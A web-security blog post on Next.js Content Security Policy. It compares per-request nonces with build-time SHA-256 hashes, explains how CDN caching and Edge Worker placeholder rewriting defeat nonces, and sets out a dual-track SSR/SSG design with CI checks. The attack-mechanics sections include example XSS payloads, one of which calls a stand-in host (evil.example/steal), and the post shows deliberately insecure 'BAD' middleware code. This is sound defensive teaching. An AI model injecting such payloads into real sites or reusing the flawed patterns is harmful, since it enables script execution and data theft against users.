---
title: "CSP nonce vs hash: why SSR and SSG need different security architectures"
date: 2026-12-31
summary: The exact difference between nonce-based and hash-based Strict CSP, why CDN caching breaks nonces, the Edge Worker placeholder signing-oracle trap, and the dual-track architecture for Next.js.
series: web-security
order: 203
part: Browser and frontend
draft: false
---

**What you'll learn:** the exact difference between a CSP nonce and a CSP hash, why Server-Side Rendering (SSR) and Static Site Generation (SSG) cannot safely share the same CSP mechanism, how an Edge Worker placeholder rewriter turns your CDN into a signing oracle, the dual-track Next.js architecture, and how to verify both tracks in CI.

When teams add [Strict CSP](/blog/strict-csp-vs-allowlists) to a Next.js app, they quickly hit an unexpected wall: enabling per-request **nonces** (cryptographic "numbers used once") forces *every page* to render dynamically on the server (SSR), disabling Static Site Generation (SSG) and Content Delivery Network (CDN) edge caching of HTML.

Understanding why — and how to keep both fast public pages and strict authenticated security — starts with what a **nonce** and a **hash** actually verify.

## The key difference in one table

Both mechanisms satisfy Google's Strict CSP model and OWASP Application Security Verification Standard (ASVS) script-control requirements, but they prove different things:

| Dimension | Nonce-based Strict CSP | Hash-based Strict CSP |
| --- | --- | --- |
| What the browser checks | The **label** on `<script nonce="...">` matches a fresh random token in the header | The exact **bytes** inside `<script>...</script>` match a SHA-256 digest in the header |
| Can a CDN cache the HTML? | **No.** Reusing a nonce across requests breaks its security | **Yes.** Script bytes and SHA-256 hashes are fixed at build time |
| Can inline data vary per user? | **Yes.** Dynamic hydration payloads work with this request's nonce | **No.** Changing one byte invalidates the SHA-256 hash |
| Attacker bypass condition | Predicting, leaking, or reusing a live nonce | Breaking SHA-256 collision resistance (infeasible) |
| Best fit | Dynamic SSR app pages (`/projects/*`, `/invoices/*`, `/settings/*`) | Static SSG / CDN-cached public pages (`/`, `/pricing`, `/docs/*`) |

## Flow 1: SSR + per-request nonce (safe)

In a dynamic SSR request, security relies on **timing and unpredictability**. The attacker prepares their [XSS](/blog/xss-from-first-principles) payload (such as a poisoned project title in PostgreSQL) *before* the victim's request happens. Your server generates a fresh nonce *during* the request inside trusted memory:

![SSR with per-request CSP nonce flow](diagram:csp-ssr-nonce-flow)

Because the attacker cannot read the server's in-memory `nonce` while HTML is assembled, any injected `<script>` tag lacks the matching attribute and is blocked by the browser.

### Concrete bad vs fixed nonce generation

Google's Strict CSP spec requires at least **128 bits of entropy** from a Cryptographically Secure Pseudo-Random Number Generator (CSPRNG), generated uniquely per response and paired with `Cache-Control: private, no-store`:

```ts
// BAD: predictable PRNG, reused across requests, and cached publicly by CDN
const STATIC_NONCE = Math.random().toString(36).slice(2);
export function middleware() {
  const res = NextResponse.next();
  res.headers.set('Content-Security-Policy', `script-src 'nonce-${STATIC_NONCE}' 'strict-dynamic'`);
  res.headers.set('Cache-Control', 'public, s-maxage=300'); // serves same nonce to everyone!
  return res;
}
```

```ts
// GOOD: 128-bit CSPRNG nonce per request + private no-store cache headers
import crypto from 'node:crypto';
import { NextResponse, type NextRequest } from 'next/server';

export function middleware(req: NextRequest) {
  const nonce = crypto.randomBytes(16).toString('base64');
  const csp = [
    "default-src 'self'",
    `script-src 'nonce-${nonce}' 'strict-dynamic'`,
    "object-src 'none'",
    "base-uri 'self'",
    "frame-ancestors 'none'",
  ].join('; ');

  const headers = new Headers(req.headers);
  headers.set('x-nonce', nonce);

  const res = NextResponse.next({ request: { headers } });
  res.headers.set('Content-Security-Policy', csp);
  res.headers.set('Cache-Control', 'private, no-store');
  return res;
}
```

### Attack mechanics when a nonce is cached or reused

- **Who is targeted:** any user visiting a CDN-cached or reused-nonce route.
- **How:** the attacker loads `/projects/demo`, reads `nonce="R9k2xP7q..."` from the cached HTML, and injects `<script nonce="R9k2xP7q...">fetch('https://evil.example/steal')</script>` via a reflected parameter or comment.
- **Impact:** the browser sees a valid matching nonce and executes the attacker's script, completely bypassing Strict CSP.

## Flow 2: The Edge Worker placeholder trap

It is tempting to keep SSG fast by outputting a fixed placeholder like `nonce="__NONCE__"` at build time, caching the HTML on a CDN, and letting a Cloudflare Worker or Lambda@Edge swap `__NONCE__` for a random nonce on each request.

Look at what happens if an HTML injection or XSS bug ever sneaks into that page:

![Edge Worker nonce placeholder replacement trap turning the CDN into a signing oracle](diagram:csp-edge-placeholder-trap)

- **Who is targeted:** any visitor to a page rewritten by the Edge Worker.
- **How:** the attacker does not need to guess the random nonce — they only inject `<script nonce="__NONCE__">evil()</script>` (or exploit a Worker that stamps *every* `<script>` tag). When the Worker runs `html.replaceAll('nonce="__NONCE__"', ...)`, it stamps the attacker's script with the valid per-request nonce.
- **Impact:** your CDN edge becomes a **signing oracle** that cryptographically authorizes attacker code.

```ts
// BAD: post-cache Edge Worker blindly rewrites placeholders
const freshNonce = crypto.randomUUID();
const rewrittenHtml = cachedHtml.replaceAll('nonce="__NONCE__"', `nonce="${freshNonce}"`);
```

> [!WARNING] Why placeholder rewriting fails
> A post-cache Worker that replaces a known placeholder (or blindly stamps every `<script>` tag) cannot distinguish legitimate build-time scripts from injected HTML. Never use placeholder rewriting on any page that can include dynamic or external input.

## Flow 3: SSG + hash-based Strict CSP (industry standard)

For static pages cached at the CDN edge, use **SHA-256 content hashes** instead of nonces. At build time, your pipeline hashes the exact UTF-8 bytes inside every legitimate inline `<script>` and publishes those digests in the static `Content-Security-Policy` header:

![SSG with hash-based Strict CSP flow at build time and browser runtime](diagram:csp-ssg-hash-flow)

Although the header hash is public, SHA-256 preimage resistance ensures an attacker cannot craft a different script with the same digest.

```ts
// Build-time script: compute exact SHA-256 digest for each static inline script
import crypto from 'node:crypto';

function cspHash(scriptContent: string): string {
  const digest = crypto.createHash('sha256').update(scriptContent, 'utf8').digest('base64');
  return `'sha256-${digest}'`;
}

// Static CDN edge response headers:
// Content-Security-Policy: default-src 'self'; script-src 'sha256-47DEQpj8HBSa...' 'strict-dynamic'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
// Cache-Control: public, max-age=0, s-maxage=86400, stale-while-revalidate=604800
```

One browser caveat: external script hashes via Subresource Integrity (SRI) work in modern Chromium and Firefox, while Safari support for external CSP script hashes has historically lagged. Google's Strict CSP guide therefore recommends a **small hashed inline loader script** paired with `'strict-dynamic'` — the browser verifies the inline loader's hash, and `'strict-dynamic'` trusts the bundles it dynamically loads.

## Operational trade-offs and the dual-track architecture

Choosing between nonces and hashes directly affects latency, cost, and routing:

- **SSR + Nonce:** every request hits your origin (higher Time to First Byte, or TTFB, and compute cost) and bypasses CDN HTML caching, but safely renders personalized tenant data (`tenant_id`, `/invoices/*`, `/projects/*`) without cache-leak risk.
- **SSG + Hash:** serves from CDN edge nodes in under 50 ms with near-zero origin load, but HTML must be **100% anonymous** — no `getSession()`, no cookie-based locale baked into HTML (put locale in URLs like `/en/` and `/zh-TW/` for CDN cache keys and SEO `hreflang`), and builds must recompute hashes whenever inline scripts change.

In production Next.js SaaS apps, split rendering into two tracks:

1. **Public static track (SSG / CDN Edge Cache):** landing pages, pricing, and docs served with **Hash-based Strict CSP** and `Cache-Control: public, s-maxage=86400`.
2. **Authenticated app track (SSR / Cache Bypass):** `/projects/*`, `/invoices/*`, and `/settings/*` rendered per request with **Nonce-based Strict CSP** and `Cache-Control: private, no-store`.

Larger teams often separate the marketing site and application onto distinct subdomains (`example.com` vs `app.example.com`) so session cookies, cache rules, and CSP policies never share a route tree.

## Verifying nonce and hash CSP in CI

- **Nonce uniqueness and no-cache test (HTTP integration):** send two sequential requests to `/projects`. Assert both carry `script-src 'nonce-...` with `nonceA !== nonceB`, at least 16 decoded random bytes, and `Cache-Control` containing `no-store`.
- **Static hash and zero-violation test (Playwright):** visit public SSG routes (`/`, `/pricing`), assert zero `securitypolicyviolation` events, verify `script-src` contains `'sha256-...'` (and **no** `'nonce-'`), and confirm `Cache-Control` allows public caching with no `Set-Cookie` header.

> [!PRINCIPLE] Core principle
> Use nonce-based Strict CSP for dynamic SSR pages and hash-based Strict CSP for static, CDN-cached pages. Never cache a nonce, never let an edge script blindly stamp nonces onto HTML, and keep anonymous public routes cleanly separated from authenticated SSR routes.
